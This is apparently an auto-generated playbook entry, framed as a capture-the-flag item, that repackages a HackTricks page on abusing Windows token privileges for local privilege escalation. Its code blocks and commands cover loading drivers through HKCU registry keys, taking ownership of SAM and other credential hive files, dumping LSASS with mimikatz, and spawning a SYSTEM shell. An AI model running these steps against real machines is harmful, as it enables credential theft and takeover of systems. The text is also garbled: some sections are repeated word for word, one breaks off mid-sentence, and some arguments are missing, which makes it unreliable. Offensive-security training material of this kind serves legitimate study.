# Abusing Tokens

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-CF3D220B9CFC96E2`
> Repository: shishirsub10/hacktricks
> Original path: windows-hardening/windows-local-privilege-escalation/privilege-escalation-abusing-tokens/README.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/windows-hardening/windows-local-privilege-escalation/privilege-escalation-abusing-tokens/README.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: forensics

**Category:** `forensics`
**Subcategory:** `memory_forensics`
**Platform:** Unknown
**Difficulty:** 

## Description

If you don't know what are Windows Access Tokens read this page before continuing: {% content-ref url="../access-tokens.md" %} access-tokens.md {% endcontent-ref %} Maybe you could be able to escalate privileges abusing the tokens you already have

## Concept

If you don't know what are Windows Access Tokens read this page before continuing: {% content-ref url="../access-tokens.md" %} access-tokens.md {% endcontent-ref %} Maybe you could be able to escalate privileges abusing the tokens you already have

## Objective

Reproduce the documented solution for Abusing Tokens and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- SeLoadDriverPrivilege
- SeTakeOwnershipPrivilege
- Dump memory
- RCE

## Tools

python, file

## Phases

### privilege_escalation: SeLoadDriverPrivilege

Thi privilege allows to load and unload device drivers with the creation of a registry entry with specific values for ImagePath and Type. Since direct write access to HKLM (HKEY_LOCAL_MACHINE) is restricted, HKCU (HKEY_CURRENT_USER) must be utilized instead. However, to make HKCU recognizable to the kernel for driver configuration, a specific path must be followed. This path is \Registry\User\\System\CurrentControlSet\Services\DriverName, where is the Relative Identifier of the current user. Ins

```python
# Example Python code to set the registry values
import winreg as reg

# Define the path and values
path = r'Software\YourPath\System\CurrentControlSet\Services\DriverName' # Adjust 'YourPath' as needed
key = reg.OpenKey(reg.HKEY_CURRENT_USER, path, 0, reg.KEY_WRITE)
reg.SetValueEx(key, "ImagePath", 0, reg.REG_SZ, "path_to_binary")
reg.SetValueEx(key, "Type", 0, reg.REG_DWORD, 0x00000001)
reg.CloseKey(key)
```

### privilege_escalation: SeTakeOwnershipPrivilege

This is similar to to SeRestorePrivilege. Its primary function allows a process to assume ownership of an object, circumventing the requirement for explicit discretionary access through the provision of WRITE_OWNER access rights. The process involves first securing ownership of the intended registry key for writing purposes, then altering the DACL to enable write operations.

```bash
takeown /f 'C:\some\file.txt' #Now the file is owned by you
icacls 'C:\some\file.txt' /grant :F #Now you have full access
# Use this with files that might contain credentials such as
%WINDIR%\repair\sam
%WINDIR%\repair\system
%WINDIR%\repair\software
%WINDIR%\repair\security
%WINDIR%\system32\config\security.sav
%WINDIR%\system32\config\software.sav
%WINDIR%\system32\config\system.sav
%WINDIR%\system32\config\SecEvent.Evt
%WINDIR%\system32\config\default.sav
c:\inetpub\wwwwroot\web.config
```

### exfiltration: Dump memory

You could use ProcDump from the SysInternals Suite to capture the memory of a process. Specifically, this can apply to the Local Security Authority Subsystem Service (LSASS) process, which is responsible for storing user credentials once a user has successfully logged into a system. You can then load this dump in mimikatz to obtain passwords:

Documented artifact:
mimikatz.exe
mimikatz # log
mimikatz # sekurlsa::minidump lsass.dmp
mimikatz # sekurlsa::logonpasswords

### exploitation: RCE

If you want to get a NT SYSTEM shell you could use: SeDebugPrivilege-Exploit (C++) SeDebugPrivilegePoC (C#) psgetsys.ps1 (Powershell Script)

```bash
# Get the PID of a process running as NT SYSTEM
import-module psgetsys.ps1; [MyProcess]::CreateProcessFromParent(,)
```

### privilege_escalation: Check privileges

The tokens that appear as Disabled can be enable, you you actually can abuse _Enabled_ and _Disabled_ tokens.

**Expected:** whoami /priv

### analysis: Enable All the tokens

If you have tokens disables, you can use the script EnableAllTokenPrivs.ps1 to enable all the tokens: Or the script embed in this post.

```bash
.\EnableAllTokenPrivs.ps1
whoami /priv
```

### privilege_escalation: SeLoadDriverPrivilege

This privilege allows to load and unload device drivers with the creation of a registry entry with specific values for ImagePath and Type. Since direct write access to HKLM (HKEY\_LOCAL\_MACHINE) is restricted, HKCU (HKEY\_CURRENT\_USER) must be utilized instead. However, to make HKCU recognizable to the kernel for driver configuration, a specific path must be followed. This path is \Registry\User\\System\CurrentControlSet\Services\DriverName, where is the Relative Identifier of the current user

```python
# Example Python code to set the registry values
import winreg as reg

# Define the path and values
path = r'Software\YourPath\System\CurrentControlSet\Services\DriverName' # Adjust 'YourPath' as needed
key = reg.OpenKey(reg.HKEY_CURRENT_USER, path, 0, reg.KEY_WRITE)
reg.SetValueEx(key, "ImagePath", 0, reg.REG_SZ, "path_to_binary")
reg.SetValueEx(key, "Type", 0, reg.REG_DWORD, 0x00000001)
reg.CloseKey(key)
```

### privilege_escalation: SeTakeOwnershipPrivilege

This is similar to to SeRestorePrivilege. Its primary function allows a process to assume ownership of an object, circumventing the requirement for explicit discretionary access through the provision of WRITE\_OWNER access rights. The process involves first securing ownership of the intended registry key for writing purposes, then altering the DACL to enable write operations.

```bash
takeown /f 'C:\some\file.txt' #Now the file is owned by you
icacls 'C:\some\file.txt' /grant :F #Now you have full access
# Use this with files that might contain credentials such as
%WINDIR%\repair\sam
%WINDIR%\repair\system
%WINDIR%\repair\software
%WINDIR%\repair\security
%WINDIR%\system32\config\security.sav
%WINDIR%\system32\config\software.sav
%WINDIR%\system32\config\system.sav
%WINDIR%\system32\config\SecEvent.Evt
%WINDIR%\system32\config\default.sav
c:\inetpub\wwwwroot\web.config
```

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `windows-hardening/windows-local-privilege-escalation/privilege-escalation-abusing-tokens/README.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/windows-hardening/windows-local-privilege-escalation/privilege-escalation-abusing-tokens/README.md
- Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/windows-hardening/windows-local-privilege-escalation/privilege-escalation-abusing-tokens.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
